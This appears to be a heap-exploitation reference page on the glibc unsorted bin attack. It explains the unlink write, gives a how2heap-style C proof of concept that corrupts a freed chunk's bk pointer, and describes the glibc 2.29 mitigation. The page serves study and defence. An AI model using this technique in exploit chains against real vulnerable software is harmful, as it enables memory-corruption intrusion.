# unsorted bin attack

> Overwrite a freed unsorted-bin chunk's `bk` so glibc's `_int_malloc` writes the unsorted-bin list head (a `main_arena` address) into an attacker-chosen location.

## Mechanism

The unsorted bin is a circular doubly-linked list whose head lives inside
`main_arena`. When `_int_malloc` walks the bin, it removes the last chunk
`victim` by **unlinking it from the back**:

```c
/* glibc _int_malloc, unsorted bin loop (simplified) */
victim = unsorted_chunks(av)->bk;
bck    = victim->bk;
...
/* remove from unsorted list */
unsorted_chunks(av)->bk = bck;
bck->fd                 = unsorted_chunks(av);   /* <-- the write */
```

That last line writes `&unsorted_chunks(av)` — an address that points back into
`main_arena` (a libc address) — into `bck->fd`. If an attacker controls
`victim->bk`, they control `bck`, and therefore control **where** that libc
address is written. Because `fd` is the first field of a `malloc_chunk`, writing
to `bck->fd` means writing to `bck + 0`; to land the write at `target`, set
`victim->bk = target - 16` (the `bk` field sits at offset `0x10` of the chunk).

!!! note
    This is a *constrained* write: the value written is whatever the unsorted-bin
    head address happens to be (a `main_arena` pointer), not an attacker-chosen
    value. It is classically used to overwrite `global_max_fast` so that almost
    any size qualifies as a fastbin, unlocking a follow-up fastbin attack, or to
    set a loop-bound / flag word to a large value.

## Walkthrough

Canonical how2heap shape (glibc < 2.29; the unsorted-bin integrity check added in
2.29 — `bck->fd != victim` — kills the naive version):

```c
unsigned long target = 0;                 /* want this to become a libc addr */

unsigned long *p = malloc(0x410);         /* large enough to skip tcache */
malloc(0x20);                             /* guard chunk: avoid top consolidation */
free(p);                                  /* p goes to the unsorted bin */

/* vulnerability: overwrite p's bk */
p[1] = (unsigned long)(&target - 2);      /* victim->bk = target - 16 */

malloc(0x410);                            /* triggers the unlink write */
/* now: target == <address inside main_arena> */
```

??? example "Expected output (how2heap unsorted_bin_attack)"
    ```
    The target we want to overwrite is at 0x... and contains 0
    Allocated the victim chunk at 0x...
    Freed the victim chunk; bk now points into the unsorted bin head
    Overwriting victim->bk with target-16
    Requesting a new chunk triggers the unsorted-bin write
    The target now contains 0x7f... (a main_arena / libc address)
    ```

The written value being a libc pointer is enough to make a counter "very large":
overwriting `global_max_fast` reclassifies large frees as fastbin frees, which
then enables `house-of-force`-style or fastbin-dup follow-ups.

## Mitigation

glibc 2.29 added `if (__glibc_unlikely (bck->fd != victim)) malloc_printerr
("malloc(): corrupted unsorted chunks");` — the unlink now verifies the back
pointer is consistent before performing the write, breaking the single-pointer
overwrite. Later work (`large-bin-attack`, `house-of-storm`) generalizes the same
"corrupt a list pointer so insertion/unlinking writes for you" idea past that check.

## References

- [shellphish/how2heap — unsorted_bin_attack.c](https://github.com/shellphish/how2heap/blob/master/glibc_2.27/unsorted_bin_attack.c)
